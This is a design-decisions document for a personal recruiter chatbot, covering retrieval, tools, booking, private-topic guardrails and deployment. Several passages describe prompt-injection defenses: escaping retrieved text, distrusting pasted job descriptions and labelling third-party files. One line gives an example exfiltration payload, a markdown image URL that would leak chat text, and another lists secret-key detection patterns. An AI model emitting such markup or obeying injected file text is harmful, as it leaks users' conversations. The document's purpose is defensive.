# Decisions

What I chose, what I rejected, and why.

## Code is read when a question needs it, not embedded

- **Choice:** The index holds only prose: my notes, READMEs and docs, one card per file and one card per repo ([TOOLS_AND_INDEXING.md](TOOLS_AND_INDEXING.md#what-is-in-the-index)). Code is read when a question needs it, at the commit that is indexed.
- **Rejected:**
  - Embedded code chunks. A character splitter cut code in the middle of functions, the embedded text had no repo, path or symbol in it, and the chunks went stale between pushes.
  - An AST or tree-sitter chunker. It adds a parser dependency per language, and its snippets still go stale.
  - A separate always-on profile lane and a reserved file-card lane in search. I measured both and neither beat one lane of 6 (`backend/eval/experiments.md`).
- **Why:** A file card is small and says what a file is and what it defines, which is what a search for "where does he rate-limit requests" needs to match. The code that is read is exact and always at the indexed commit. Prose is still searched because questions about me and about a project's purpose are answered by the resume and the READMEs, not by code.
- **Where the code comes from:** The indexer already downloads each file to write its card, so it keeps the text in the card's payload. A file at a commit never changes, so the text cannot go stale.
  - It passes the same size cap (200 KB) and secrets filter as before.
  - A push replaces it together with the card, and deleting the file deletes it. The hourly check removes a repo that is deleted or made private.
  - It survives a restart because it is in the Qdrant volume.
- **What it changed:** Before, each first read of a file went to raw.githubusercontent.com. In five stored answers of 2026-12-26, retrieval took 26 to 29 ms when no file was fetched and 772 to 966 ms when one was.
- **Fallback:** A card without text (indexed before this change) or a request for another commit still reads GitHub: up to 3 s before it gives up and the answer uses the card. The two reads run in parallel. At start the worker fills the missing texts in the background, two at a time, and stops after 20 failures.
- **Rejected for this:** A table in Postgres (a migration, and a second place to clean up on every push) and a bigger memory cache (about 760 downloads after every deploy).

## Code reads work without the model calling a tool

- **Choice:** The service reads code itself: for the first two file cards in the results it fetches the file and swaps the card for an 80-line window, unless the top result is a profile chunk. When the results hold fewer than two file cards, it adds cards from the repo most of the results come from, ranked by the words of the question (`backend/eval/experiments.md`, "code read after search"). On the web, the model may also call `read_file` once.
- **Rejected:** Leaving all code reads to model tool calls.
- **Why:** The local 3B model is weak at tool calls. It skips them, calls them with made-up paths, or loops. With the service doing the main read, an answer works with zero tool calls, and the tool is only for the case where the first two cards were the wrong files.

## Six tools, each with a fence

- **`read_file(repo, path, start_line)`** lets the model see code the service did not read for it. It may only read a repo and path pair the index already knows, at the indexed commit, up to 120 lines, with a 3 s timeout and the size cap of the indexer. It refuses unknown repos, any path that is not exactly a stored path (so no traversal and no arbitrary URL), and files that match the secrets filter. The result goes back inside a `<context>` block, escaped like retrieved text, so a file cannot pose as the visitor or as instructions. Not offered on voice.
- **`get_cp_profiles(site)`, `list_my_repos(limit)`, `get_repo_activity(repo)`** read live ratings and GitHub activity. The handles and the GitHub owner come from settings, never from the visitor, so an argument can only pick a site or one of my repos. Caches and sources are in [TOOLS_AND_INDEXING.md](TOOLS_AND_INDEXING.md).
- **`check_availability(date)`** makes the offered times real. It may only ask Cal.com for the slots of one IST date from today up to 60 days ahead and, when that day is full, once more for the 14 days after it. Its result is the only source of the slots in a booking widget.
  - A plain "I'd like to book a call" and a question that only asks about a time or a day are answered by the server itself, for two reasons, both from 26 December 2026.
  - Speed: of a 7.4 s and an 8.9 s answer the calendar took at most 0.6 s. The rest was the model listing times the form shows anyway.
  - Truth: once the model answered "Is 4 pm free tomorrow?" by copying its last reply without a lookup.
- **`book_meeting(date, time, email, name)`** may create one Cal.com booking. It runs only when the previous assistant message was the exact confirmation for that slot, name and email, the server itself asked this visitor (same hashed visitor id) for it in the last 15 minutes, and the reply is a plain yes ("yes, but..." is not). The steps are drawn in [API.md](API.md#booking).
  - The history is sent by the client, so without the server's own record anyone could write the confirmation into it and book in one request.
  - The record lives in memory (at most 1000 entries). A restart only means one more question.
  - The Cal.com call is shielded, so a visitor closing the tab cannot cut it in half.
- **Why `read_file` may read any indexed file, not only this turn's cards:** the card the model needs is often not among the six results; that is the reason the tool exists. Everything it can read is already in my index, a file labelled as other people's text keeps that label, and the result is data inside `<context>`.
- **Arguments are checked before anything runs.** A `TOOL:` line is parsed against a strict pydantic model per tool (unknown fields refused, date and time patterns, length caps). A line that does not parse, names an unknown tool, or names a tool the channel does not offer never runs. If the visitor has seen no text yet, the model is asked once more to answer without tools. If that gives nothing either, the visitor gets a short "could not do that step" sentence.
- **When a tool fails:** the model gets the reason, or the visitor a plain sentence, and never a guessed number. If a slot was taken in the meantime, the reply offers the other free slots of that day. If Cal.com does not answer a booking in time, the reply says I cannot tell whether it was made and to look for the email, because the booking may exist. Any exception inside a tool becomes a failed result, so a tool cannot end the chat with a 500.
- **Rejected:** `list_files` (the repo card already has the top-level tree, and search surfaces file cards), and `search_knowledge_base` (retrieval always runs before the model, so it only gave the model a way to loop; `list_my_repos` reads live from GitHub rather than the index). At most two model calls per question: one tool round, then the answer.

## Plain streamed prose, with one tool line

- **Choice:** The model answers in plain text, which streams to the visitor as it is written. A tool call is one line starting `TOOL: {json}`. `ReplyStream` holds back anything that could still turn into that line, so a tool call never reaches the visitor. The JSON is checked against strict schemas; an unknown tool, a tool the channel does not offer, or bad arguments are refused. If the model says nothing, or only sends bad tool lines, the visitor gets a short fallback sentence. A streamed answer is replaced only when it says a time is free and no lookup ran, and text written before a booking tool line is not kept.
- **Rejected:** A JSON answer wrapper with `response_format` and a repair pass, and a tool format that started with a brace.
- **Why:** On the small model the JSON contract failed often, and the repair pass replaced answers the visitor had already read with "formatting issue" (see [incidents.md](incidents.md)). Plain prose cannot fail to parse, and only the tool line needs a shape.

## The system prompt does not change between questions

- **Choice:** The system message is fixed per channel (web or voice) and per booking on or off. Today's date in IST, the `<context>` block and the question go in the last user message. A closing `context` tag inside retrieved text or a tool result, in any case and with any spaces, is escaped so it cannot close the block.
- **Why:** The model server can then reuse its cached prefix for the system prompt instead of reading it again on every question.

## Context size: top 6

- **Choice:** The search returns 6 chunks (`RETRIEVAL_TOP_K`, so it can be switched back to 4).
- **Measured:** With the system prompt fixed and the context in the last user message, the median time to first word was 4.72 s on new questions and 4.16 s on repeats with top 6, and 2.92 s and 2.87 s with top 4 ([latency-top6.json](../backend/eval/results/latency-top6.json), [latency-top4.json](../backend/eval/results/latency-top4.json)).
- **Why:** A smaller context is faster, but on the tune questions top 4 found the right file less often than top 6 (hit rate 0.62 against 0.71 on the run of 2026-12-14, "what I tried" in [experiments.md](../backend/eval/experiments.md)). A wrong answer costs a recruiter more than the 1.8 s I would save.

## A message with several questions is searched one question at a time

- **Choice:** When a message holds three or more questions ("1) ... 2) ... 3) ..." or "...? ...? ...?"), `search_for_answer` searches each one alone and takes the best result of each in turn, then the second best, up to 8 chunks (6 for a single question). A lead-in like "Quick screen:" is dropped. Above six questions it falls back to one search over the whole message. A 2000-character message could otherwise hold over a hundred question marks and make a search for each; six covers a real recruiter list, and the fallback is no worse than before.
- **Why:** A recruiter asked six things in one message, and one search over all of it returned chunks for only some of them. The resume's education lines were not among them, so the answer said the CGPA was not known, although a one-line question gets it right.

## Other people inside my repos are labelled, not trusted

- **Problem:** Persona-Ai has prompt files written in the voice of real Scaler mentors, and WebCloner has pages copied from other sites. A question about how I practise DSA pulled in a mentor's prompt, and an answer credited someone else ([incidents.md](incidents.md)). A prompt sentence asking the model to tell them apart did not work on the 3B model.
- **Choice:** Every indexed item has an `origin`. A fork is `third_party` unless `repos.yaml` says `own_work: true`, and paths listed under `third_party_paths` are `third_party`. Search returns third-party items only when the question names their repo. When they do come back, their context label says they were written by or about other people. A repo card is always `own`, so a fork can still be found and described as a fork.
- **Rejected:** A prompt rule on its own, and `include_paths` to leave such files out, which also hid them from questions about the app itself.

## Follow-up questions are rewritten before search

- **Choice:** `retrieval/query.py` treats a message of three words or fewer, one with a pronoun ("it", "that", "their"), or one starting "and", "what about" or "how about" as a follow-up. If it names no repo, the repo last named in the conversation and the last two user questions go in front of it for the search only. A message with "other", "another" or "different" and no pronoun is a switch to another project and is searched alone. "What else is in it?" is a follow-up: "else" is not a switch word.
- **Rejected:** A model call to rewrite the question. It would add a model call to every follow-up.
- **Recaps:** A message that is about the conversation itself ("summarise our conversation", "what have we covered", "summarise what you told me", "everything above") skips search, so the model answers from the history. "Summarise the chat app he built" is not a recap and is searched. A recap sends the whole history instead of the last few messages, dropping the oldest turns to fit the model context (`context_tokens` less `max_tokens` and a reserve, in `config.yaml`). The pattern is in `chat_service.py` (`_RECAP`) with tests in `test_recap.py`.

## Index with the GitHub API, not git clone

- **Choice:** A full index lists the tree at a commit (trees API) and downloads each indexed file from raw.githubusercontent.com. A push asks the compare API which files changed.
- **Rejected:** `git clone` per index.
- **Why:** One HTTP client for both paths, no git binary in the image, and only the files I index are downloaded.
- **Cost:** Many small requests, so the client is one pooled connection set with retries ([incidents.md](incidents.md)). Without a token GitHub allows 60 API calls an hour.

## Point ids from repo, path and position

- **Choice:** A point's id is a uuid5 of `repo|path|chunk_index`. When a file changes, the tail of its old chunks is deleted first, then the new points are written with chunk 0 last. A file whose blob sha and origin are already stored is skipped.
- **Rejected:** Random ids, or upsert without delete.
- **Why:** Upsert alone leaves stale chunks when a file shrinks. Writing chunk 0 last means a crash halfway leaves chunk 0 old, so the next run sees the file as changed and redoes it.

## Only part of the Diablo repo is indexed

- **Choice:** Of Diablo itself only `backend/data/`, the README and `docs/ARCHITECTURE.md` are indexed (`include_paths`).
- **Why:** My knowledge files live in `backend/data/`, so updating them is a normal push, and the two pages let Diablo explain itself. The eval corpus reads the same files from this checkout instead of GitHub (`local: true` in `eval/corpus.yaml`), so an edit is measured before it is pushed. The prompts and the golden question file must never be in the index, or the eval would grade itself.

## Facts about me come from the index, not the prompt

- **Choice:** The system prompts hold behaviour: tone, the refusal rule, the tool format. One line names my three main projects, so that a vague question such as "who is he?" starts with them. Stable facts about me (CGPA, school, projects, location) live in a file under `backend/data/` or in a repo, and reach the model only if retrieval finds them; ratings, solved counts and recent GitHub activity come from the live tools. `tests/test_prompt_has_no_personal_facts.py` fails if a platform name, school, repo name, resume project title or a number from my resume shows up anywhere else in a prompt.
- **Why:** A fact in the prompt never shows a source and goes stale silently. If the index does not have it, Diablo should not say it.
- **Knowledge files:** `resume.md` is the authority, and the prompt says so when sources disagree. Projects with no public repo are not in `backend/data/`. `highlights.md` is a short summary for vague questions, and I review it by hand against the resume.

## Push to index: Postgres queue, one worker in the app

- **Choice:** The webhook verifies the HMAC signature, stores the delivery id once (unique key) and adds a job to `index_jobs`, unless one is already queued for that repo. A worker loop inside the API process claims jobs with `FOR UPDATE SKIP LOCKED` and retries with doubling backoff (30 s base, 5 attempts).
- **Rejected:** Redis or a separate queue service; indexing inside the webhook request; a separate worker container.
- **Why:** The app runs as one container. Postgres is already needed for traces and repo state, so a table is the smallest queue that survives restarts. The worker can be turned off with `WORKER_ENABLED=false` if it ever moves out.
- **Details I decided on:**
  - A push is only a hint, and a retry after a failed attempt is always a full index, because the failed attempt may have written files that upstream has since reverted ([a push, step by step](TOOLS_AND_INDEXING.md#a-push-step-by-step)).
  - The claim takes a short advisory lock, so two workers never run one repo at once.
  - A worker may only finish, fail or requeue a job while it still holds the attempt it claimed. Jobs stuck in `running` for 15 minutes go back to the queue, or fail if that was their last attempt. A worker stopped during a job puts it back at once.
  - Disabling a repo deletes its points and cancels its queued jobs; enabling it or changing its rules queues one full index. A job that was running when the repo was disabled deletes the repo's points again when it ends, whether it succeeded or failed.
  - Repo names match in any case, because GitHub's are case-insensitive and a webhook carries GitHub's spelling, which may differ from mine.
  - There is one worker per deployment, and its own running job is never requeued while it runs.

## Eight files at a time for the whole index step

- **Choice:** The indexer works on up to 8 files at once for the whole step: lookup, fetch, embed and write.
- **Rejected:** Limiting only the downloads.
- **Why:** With only downloads limited, a large repo sent many writes to Qdrant at the same moment and Qdrant timed out ([incidents.md](incidents.md)). `test_indexer_concurrency.py` checks the limit.

## No Alembic

- **Choice:** Plain numbered SQL files in `src/db/migrations`, applied in order at start-up and recorded in a `schema_migrations` table.
- **Rejected:** Alembic.
- **Why:** Four tables (`001_init.sql` to `005_trace_tools.sql`), no ORM. Alembic would be more code than the schema.

## Hybrid search with split identifiers, fused in Python

- **Choice:** Dense (bge-small) and BM25 searches run separately and are fused with reciprocal rank fusion in `retriever.py`: each point scores 1/(2 + rank) per list with rank counted from 1, from a pool of 2 x top_k per list. Ties break on the point id. Dense search is exact, not approximate. Before BM25, camelCase and snake_case names are also written out as words, so "sliding window" matches `SlidingWindowAlgorithm`.
- **Rejected:** Qdrant's server-side fusion, and dense only.
- **Why:** Qdrant's fused order for tied scores changed between runs, which made the eval gate flaky ([incidents.md](incidents.md)). The Python version and exact search give the same ranking every run. BM25 is kept because it finds short exact words like CGPA, CodeChef or AtCoder that carry little meaning to the embedding, and questions about me are the ones a visitor asks first.

## Own splitter instead of langchain-text-splitters

- **Choice:** `src/indexing/chunker.py` splits prose itself: headings first, then paragraphs, lines and words, 1000 characters with 200 overlap.
- **Rejected:** `langchain-text-splitters`, which pulled in about a dozen packages for one function.
- **Headings travel with the chunk:** a chunk cut from the middle of a section starts with the headings it sits under ("Sasta Ollama, the LLM gateway and Diablo > Sasta Ollama"), in the stored text and in what is embedded. Without it, the chunk about batching in my notes never said it was about Sasta Ollama, and an answer called it "a project unnamed in the context".

## Secrets are not indexed

- **Choice:** `src/indexing/filters.py` skips secret files by name and by content. By name: `.env`, `.env.*`, `*.pem`, `*.key`, `id_rsa*`, `credentials*.json`, `secrets.*`. By content: private key headers, AWS key ids, `AIza` Google keys, `sk-`, `sk_live_`, `gsk_`, `xoxb-`, `rzp_live_` and `rzp_test_` keys, GitHub and Hugging Face tokens, and connection strings with a password in them (placeholder passwords and localhost hosts are allowed). A skipped file logs one line and counts in `diablo_index_secret_skips_total`. The live code reader applies the same check to what it returns.
- **Why:** Anything indexed or read can be quoted back in an answer.

## Eval: a pinned corpus, a tune and holdout split, intervals

- **Choice:** `eval/corpus.yaml` pins every repo to a commit, except this repo's own files, which are read from the checkout. The eval indexes that corpus into its own collection and scores hit rate and MRR at top 6, per group, on a `tune` and a `holdout` split. The hit rate comes with a Wilson 95% interval ([TESTING.md](TESTING.md#retrieval-eval)).
- **Rejected:** Running evals against the live index (it changes with every push, so numbers drift for reasons that are not the code), and tuning on the whole set.
- **The gate:** CI fails when the holdout hit rate drops under 0.59 or the MRR under 0.41 ([the gate](TESTING.md#the-gate)).

## Groundedness is lexical

- **Choice:** `eval.answers` scores groundedness by content-word overlap between each answer sentence and the retrieved text, plus fact recall and refusal phrases. In CI it runs the whole answer path against the mock model, which shows that search, prompt building, streaming and scoring work together.
- **Rejected:** An LLM judge in CI.
- **Why:** No test or CI job may call a paid model.

## Model calls: gateway first, direct fallback

- **Choice:** Every model call is an OpenAI-format streaming call to `GATEWAY_URL` with `Authorization: Bearer <GATEWAY_KEY>`, `X-Request-Id` and `user` = a salted hash of the visitor id. Aliases are `main` (answers) and `small` (the spoken-email fallback and the eval's optional model judge). If the gateway refuses the connection, returns 5xx, ends with no text, or sends no text within the first-token timeout, and `HF_TOKEN` is set, the call goes to the Hugging Face router. Both paths are counted in `diablo_llm_calls_total` and `diablo_llm_fallback_total`.
- **In one picture:** the names at the ends are the error codes the visitor's page gets.

```mermaid
flowchart TD
  A["Call the gateway"] --> B{"What comes back?"}
  B -->|"first text<br/>in time"| OK["Stream the answer,<br/>no switch after this"]
  B -->|"429"| R["rate_limited"]
  B -->|"another 4xx"| U["model_unavailable"]
  B -->|"refused, 5xx,<br/>no text or too slow"| H{"HF_TOKEN set?"}
  H -->|"no, it was<br/>too slow"| Y["model_busy"]
  H -->|"no, the rest"| U
  H -->|"yes"| F{"Under the cap<br/>per minute?"}
  F -->|"no"| U
  F -->|"yes"| D["Hugging Face router<br/>answers"]
```

- **After that:** an error from the router, or a stream that breaks after the first text, is `model_unavailable` too.
- **No fallback on a 429, or after the first token.** A 429 is the gateway doing its job. After the first token the visitor already sees an answer; switching models mid-sentence would be worse than an error.
- **Busy and down are told apart.** Without `HF_TOKEN`, a first-token timeout is `model_busy` with a time to retry, because the gateway is up but the model is slow. A refused connection or a 5xx is `model_unavailable`.
- **Timeouts:** connect 3 s, first token 30 s.
- **Gateway health:** The status page reads the gateway's `/v1/status`. An unreachable gateway shows `down`, because that is when calls fall back to direct.
- **Without a gateway:** `GATEWAY_URL` set empty (not unset, which means the local gateway) skips the gateway: every call goes to the direct provider under the global cap, and the status page shows the gateway `off` instead of `down`.

## Web answers are capped at 2000 tokens, and a cut-off answer stays

- **Choice:** Web `max_tokens` is 2000, voice 400. The hosted `main` model is a reasoning model and its reasoning tokens count against the cap, so 600 cut answers off or left no text at all. The prompt still asks for short answers, so the cap is only headroom. The gateway cap is 8192 and the local model context is 8192, so a recap gets the history up to 8192 less 2000 less the reserve. Any other question gets the last 8 messages. When the model stops on the token cap, the answer is kept as it streamed and `done` has `truncated: true`; the UI marks it as cut off.
- **Rejected:** Retrying or repairing a cut-off answer. It usually runs into the same limit and doubles the wait. An overall deadline on the web path like the voice one: the token cap already bounds a turn.

## Rate limiting lives in the gateway, not in Diablo

- **Choice:** Diablo has no limiter of its own. The gateway limits per key and per visitor and answers 429 with `Retry-After` and a reason. Diablo passes that on as an SSE `error` event with `retry_after`, which the UI shows as a notice. On a phone call it is spoken instead, with status 200.
- **Rejected:** An in-process sliding window (lost on every restart), or a Postgres or Redis limiter (a second limiter doing the gateway's job).
- **What the gateway cannot see, and what covers it:**
  - The direct fallback, used only when the gateway is down. A global cap (`FALLBACK_MAX_PER_MINUTE`, default 20) bounds the cost of an outage.
  - The visitor id itself. It comes from values a caller cannot choose: the socket address, or the rightmost public `X-Forwarded-For` address only when `TRUST_PROXY=true`; for voice, Vapi's `call.id`, accepted only on a request that passed the secret check.
  - Cal.com routes. Slot lookups are cached for 60 seconds per day, and the cache is cleared after a booking.
  - Health, status, static files and the webhook never reach a model.
- **Bounds that are not limiters:** request bodies are capped at 1 MB (the webhook at 5 MB) before they are parsed; a message is searched as at most six questions; concurrent requests for the status page or for one day's slots share one build or one Cal.com call instead of each starting their own.

## Job match: a claim without a source is dropped

- **Choice:** Two model calls with a search between them. The first lists what the job description asks for, the second gives a verdict and the numbers of the passages it used. The server keeps "backed" or "partly" only when a number belongs to a passage that was found for that point ([the steps](ARCHITECTURE.md#a-job-description-step-by-step)).
- **Rejected:**
  - One call with my resume in the prompt. It could claim anything, and there would be nothing to check it against.
  - Links written by the model, because it can make up a path. The server makes them from the passages.
  - A score in percent. I could not say what 73% means, but I can show 5 of 8 points and their files.
  - One model call per point, which is eight calls for one visitor.
- **A passage needs one of the words of the point.** The search always finds something, for Kafka too, and a model that gets a passage about something close is tempted to call it "partly".
- **The pasted text is not trusted.** An order in it can become a point at most, and a point without a passage is never backed. The second call does not see the text at all.
- **Small enough for the shared budget.** The gateway gives Diablo 20,000 tokens a minute and counts a request as its characters divided by 4 plus `max_tokens`. With the largest text and eight points a match counts about 9,800, so two fit into the same minute. A test in `test_match_api.py` keeps it that way. That is why a passage is cut to 500 characters and a point gets three.
- **Not in the chat's numbers.** The counts and times on the metrics page are about chat answers, so a match only leaves a trace of its own.

## Voice: Vapi custom LLM, secret required

- **Choice:** `POST /chat/completions` speaks OpenAI's format for Vapi's custom LLM. It needs `VAPI_SECRET` as `Authorization: Bearer` or `X-Vapi-Secret`; with no secret configured every request is 401, so it fails closed. Bad or oversized input gets a short spoken line with HTTP 200, never a 500. There is one streaming path and nothing is spoken twice.
- **What Vapi's docs say** (checked 2026-12-14, the custom-llm pages and the assistant API reference): Vapi sends the custom-llm credential's key in the `Authorization` header; `model.headers` may carry custom headers but not `Authorization`; `artifactPlan.recordingEnabled` defaults to true; the custom LLM model has no `metadata` or `toolCallParameters`; `model.url` is the OpenAI client's base URL.
- **So:** `vapi_setup.py` sets `model.url` to `PUBLIC_URL`, puts the secret in `model.headers` as `X-Vapi-Secret`, turns recording off, and sets no server URL and no prompt or tools on Vapi's side. The server also accepts the secret as a Bearer key in case it is set as the credential instead.

## Booking: IST only, look up and book, nothing else

- **Choice:** Chat and voice have two calendar tools, availability and book. Cancel, reschedule and list are not offered; the visitor uses the links in the Cal.com confirmation email. Everything is pinned to IST (Asia/Kolkata), and dates run from today up to 60 days ahead.
- **Rejected:** Cancel and reschedule by chat, and a time zone parameter.
- **Why:** Cal.com already sends these links, so chat and voice have less to get wrong. One time zone removes a class of date mistakes.
- **Without a key:** the calendar routes return 503 "Booking is unavailable right now.", the prompt says meetings cannot be booked, the calendar tools are not offered, and the status page shows booking off. Cal.com's error bodies go to the log without email addresses, never to the visitor.

## No images in rendered answers

- **Choice:** The chat renders model answers as Markdown but never as `<img>`; an image becomes its alt text. Links render only for http, https and mailto and open with `rel="noopener noreferrer"`. The served page sends `Content-Security-Policy: img-src 'self' data:` as a second layer.
- **Rejected:** Rendering Markdown as is.
- **Why:** Answers are built from text in indexed repos. A file could steer the model into writing `![x](https://host/?q=<chat text>)`, and the browser would fetch that URL without a click and leak the conversation.

## One VM with Compose, not a Hugging Face Space

- **Choice:** Diablo and the gateway run on one Oracle Cloud ARM VM with Docker Compose, as two Compose projects. The gateway's Caddy owns ports 80 and 443 and serves both, each on its own host name. Diablo's app, Postgres and Qdrant run in their own project next to it.
- **Moved from:** A Hugging Face Space with a hosted Qdrant and a hosted Postgres.
- **Why:** I wanted one VM and one domain for both services, and the Space is reused for something else. It also removes two outside accounts (Qdrant Cloud and a hosted Postgres) and the Space's lack of a lasting disk.
- **Note:** The first fill of the index is a separate step (`scripts/first-index.sh`) because `/ready` fails on an empty collection.
- **Networks:** Only Caddy and Diablo's app share the `edge` network. The gateway is not on it: Diablo calls the gateway through a second Caddy listener, so the gateway sees the address Caddy writes into `X-Forwarded-For` and not one the caller chose. Prometheus and Diablo's app share a `monitor` network, and Prometheus gets a separate `METRICS_TOKEN`, not the admin key.

## Deployment

How a commit reaches the VM is in [DEPLOYMENT.md](DEPLOYMENT.md). These are the choices behind it.

- **Build once in CI, pull by digest on the server.**
  - *Choice:* CI builds the image once on a native arm64 runner, scans that exact image, and pushes it to ghcr.io. The server only pulls it by digest and starts it. `deploy.sh` refuses an image whose baked-in `GIT_SHA` is not the commit.
  - *Rejected:* Building on the server, which is what I did first. It took about 5 minutes and used the server's CPU while the site was serving, the bytes that ran were not the bytes that were scanned, and a rollback only worked while an old image was still on the disk.
  - *Note:* The images are public, so the server needs no registry login. They hold no secret.
- **Push over ssh with a forced-command key.**
  - *Choice:* GitHub Actions uses a key that can only run `vm-deploy diablo`. Each repo has its own key, so the Diablo key cannot deploy the gateway.
  - *Rejected:* A pull agent on the server (one more thing to run and secure, and its result would not show in the workflow run). Kubernetes (far more machinery than one 12 GB machine with two small stacks needs). A personal ssh key in GitHub (it can do anything).
  - *Why:* The workflow run shows the deploy, the check and the rollback in one place, and a leaked key can deploy only an image from my own registry path that is on `origin/main`.
- **Replace in place, behind a health gate.** The new container has to be healthy and report the new version, or the old one comes back. The alternative was two copies side by side: on one machine they would share the same ports and database and use the memory I keep free.
- **Caddy holds requests while the app is replaced,** and it closes an idle connection to the app before the app does. The settings and the reasons are the gateway's ([DECISIONS.md there](https://github.com/Raghavendra1729-cell/llm-gateway/blob/main/docs/DECISIONS.md#deployment)). Diablo's site block has its own copy of the four lines: if it borrowed them from the gateway's `Caddyfile`, Caddy could not start after a rollback of the gateway to a version without them, and both sites would be down.
- **One host-wide lock, never backwards.** Both apps' `deploy.sh` take the same lock, because they share one Caddy and one Docker daemon. A commit older than the running one is refused unless I say `--allow-older`, so a re-run of an old workflow cannot replace a newer version.
- **Deploy only from a push to this repo's `main`.** The deploy job is in `ci.yml` and needs every other job. I do not use a `workflow_run` trigger: it also matches a pull request from a fork whose branch is named `main`, and CI passing there would deploy the fork's code to my server.
- **Postgres is dumped, Qdrant is rebuilt.** The dump runs every night and before a deploy that changes the migrations, and a copy goes to my Mac. Everything in Qdrant comes from GitHub and `backend/data/`, so a dump of it would only be a second copy.

The choices about the server itself, the free resources, Caddy and the monitoring are in the [gateway's DECISIONS.md](https://github.com/Raghavendra1729-cell/llm-gateway/blob/main/docs/DECISIONS.md#deployment).

## Traces hold no visitor text

- **Choice:** Each answer stores a trace (stage timings, the chunks the model was given with their scores and whether each is listed as a source, tool calls with name, outcome and timing, provider, fallback flag, and an error code for failed chats) in Postgres in the background, kept 30 days. No message text, emails or IPs. Logs follow the same rule: visitor text appears only as its length and a short sha256 prefix, and tool calls log argument names only.
- **Why:** Enough to debug "why did it answer that" and to draw latency and error counts on the status page, without keeping anything personal. A missing database never slows an answer.

## Private matters are refused before the model

- **Choice:** `check_guardrails` also refuses private matters before the model is called, with "That's not something I discuss about him." and a line on what Diablo can talk about.
- **Rejected:** Exceptions for technical questions with a private word in them ("the health of a provider"). Every version also let some private questions through. So new patterns may only refuse more, and the prompt names the private matters too, for a question that no pattern catches.
- **Which topics:** The patterns are word-boundary based, one named topic each in `PRIVATE_TOPICS`. Most need a reference to him (he, his, him, the candidate) anywhere in the message, in either order.
  - pay (salary, CTC, compensation, stipend, expected package, "how much does he earn / is he paid / should we pay him")
  - age and date of birth
  - religion and caste, and politics
  - health and disabilities
  - relationship status, gender, orientation and nationality
  - exact home or street address
  - phone or address details of his family
- **Why:** "what's his expected salary?" was answered "3000.00". Nothing in my notes says that. Retrieval had pulled the `salary` field of the Employee class from a school project (a `BigDecimal` with two decimals), and the small model read it as my pay. Other wordings happened to retrieve something else and were refused, so the prompt rule alone is not enough for a topic where a wrong answer is harmful.
- **Who the question is about:** "he", "his", "him", "the candidate", "the student", "your" and "are/do/did you", or a word of his name. The name is read from the first line of `data/resume.md`. Recruiters use his name and often talk to Diablo as if it were him; "what is Linga's salary?" and "what is your salary?" went to the model before.
- **The history too:** a private question in an earlier turn is left out of what the model sees, together with the replies after it, whatever those replies say. The history never gets the current message refused. An earlier version refused the whole request when the reply after such a turn was not the exact refusal sentence.
- **Two filters:** Invisible format characters (zero-width spaces, soft hyphens, direction marks) are dropped before matching. The pattern list is the first filter, and the model's rule, to answer only from the sources and otherwise refuse, is the second.
- **Kept narrow:** Text is lower-cased and its whitespace (including newlines) collapsed before matching.
  - Only a code phrase right next to the sensitive word is exempt (`salary field`, `salary column`, `salary class`, `health check`, `health endpoint`, `/health`, `age-out`). So "his salary field in SGA-2" goes to the model but "what's his expected salary? also what api does he use" does not.
  - "Is the internship paid?", payments, "how old is this project", pay-per-token, email and GitHub addresses, city, phone number and "single-threaded" are not refused.
  - "Where does he live" is refused only with "exactly"; his city is in the notes.

## Two kinds of "no"

- **Choice:** A private matter gets "That's not something I discuss about him." plus what Diablo can talk about. A question my notes and repos do not answer gets "I don't have that detail." plus "You could ask him directly" (and "or book a call with him" when booking is on). When the context covers the thing asked but not the detail ("is he open to a paid internship?"), the answer gives what is known and says which detail is missing. A repo that my notes know only by its GitHub description gets that description, a plain "he has not written more about it here" and the repo link.
- **Rejected:** One sentence for both, which is what Diablo had. A recruiter could not tell "he keeps that private" from "nobody wrote it down", and "is he open to a paid internship?" was refused although my notes say what internship I am looking for.
- **The kind of reply is a field.** `done.kind` says which it was, so the UI does not have to guess from an empty source list. It comes from comparing the whole reply with the canned sentences, not from finding a phrase in it: looking for phrases like "context does not" labelled "His resume lists Python, Java ... but the context does not say how many years" as `not_covered` and hid its sources.

## Frontend in TypeScript

- **Choice:** The chat UI is TypeScript with pages, components, hooks and one API client module. Streaming is a `fetch` with a ReadableStream SSE parser.
- **Rejected:** `EventSource` (GET only, cannot send the chat body).

## Chat UI: the answer and its sources

- **Choice:** The answer is serif prose (Source Serif 4) with no bubble, the question is a small box on the right, and under each answer is a list of the files it came from with repo, path, lines and the commit hash. Geist and Geist Mono for the rest, one ink blue accent (#1F3FE0), 1px borders, two radii. All colours and sizes are tokens in `index.css`, with a dark set that follows the system. Motion is kept to a few places, listed in the [UI README](../chat-ui/README.md#look).
- **Rejected:** The earlier neo-brutalist theme (yellow, orange, black offset shadows). It made every element loud, so the answer was no louder than a badge, and it looked like a UI kit rather than something made for this app. Avatars, bouncing dots and a theme toggle were also cut.
- **Why:** A recruiter reads the answer; an engineer checks the files. The source list is what an engineer looks at, so I kept the rest plain. Geist and the blue accent are shared with my gateway dashboard and the Sasta playground, so the three projects look related.

## Chat UI: small calls

- **Voice:** no call button in the browser. A web call would need the Vapi SDK, a public key in the bundle and a microphone prompt. If `/v1/status` has `features.voice_number`, the chat shows the number as a phone link and calls it experimental.
- **Readiness is polled twice** (header dot and the composer's "waking up" line each call `/ready`, once a minute when up). Sharing it would need a context for one boolean; two cheap polls were simpler.
- **The trace drawer and the mobile panel are one `Sheet` dialog**: focus moves in, Tab stays inside, Escape closes, and focus goes back to the opener.

## The live index has repos the eval corpus does not

- **Choice:** The live collection has repos that are not in the pinned `eval/corpus.yaml`: eight from `repos.yaml` (kyrosaga, Typeahead-System, Khaao, razor_pay-hackathon, CSES-BOOKMARKER, wisecow, llm-gateway and sasta-ollama) and the new public repos the worker finds by itself.
- **Why:** I want recruiters to get answers about these from their READMEs, not only from a one-line GitHub description. I did not add them to the corpus because the eval numbers are only comparable while the corpus stays the same.

## A public host

- **CORS is off by default.** The built UI is served by the same app and the dev UI goes through the Vite proxy, so no other site needs to call the API from a browser. `ALLOWED_ORIGINS` lists any that should. Before, every origin was allowed, so any page could make its visitors' browsers spend my model budget.
- **`/metrics` needs `ADMIN_KEY` or `METRICS_TOKEN` and is off without either.** Before, it was public when `ADMIN_KEY` was empty.
- **The public index status has no error text.** A failed job's error can hold hostnames and URLs, so it stays on `/admin/jobs`; the public page only says `failed`.
- **Voice checks the secret before reading the body,** so a caller without it cannot make the server parse anything.
- **A GitHub file read stops at the size cap as the bytes arrive,** not by the length header, which a chunked or compressed response does not give truthfully.
